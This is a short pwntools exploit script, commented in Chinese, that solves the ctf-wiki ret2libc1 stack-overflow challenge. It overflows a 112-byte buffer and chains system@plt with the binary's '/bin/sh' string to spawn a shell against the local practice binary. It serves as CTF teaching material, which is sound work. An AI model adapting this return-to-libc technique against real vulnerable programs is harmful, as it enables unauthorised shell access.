#!/usr/bin/env python3
# ret2libc1
# 目标二进制：ctf-wiki/ctf-challenges  pwn/stackoverflow/ret2libc/ret2libc1/ret2libc1
#             （与课件地址一致：偏移 0x6c+4 = 112，system@plt = 0x08048460，/bin/sh = 0x08048720）
#
# 要素齐全：有 system@plt，也有 "/bin/sh" 字符串。
# 直接构造 system("/bin/sh") 的栈帧：返回地址 -> system@plt -> 占位返回地址 -> 参数。
from pwn import *
import os

context.arch = 'i386'
context.log_level = 'info'

os.chdir(os.path.dirname(os.path.abspath(__file__)))   # 允许从任意目录运行
elf = ELF('./ret2libc1')

system_plt = elf.plt['system']              # 原题：0x08048460
binsh      = next(elf.search(b'/bin/sh'))   # 原题：0x08048720

offset = 112
payload  = b'A' * offset
payload += p32(system_plt)      # main 返回后进入 system
payload += p32(0xdeadbeef)      # system 的返回地址（占位）
payload += p32(binsh)           # system 的参数 "/bin/sh"

io = process('./ret2libc1')
io.recvuntil(b'RET2LIBC >_<')
io.sendline(payload)
io.interactive()
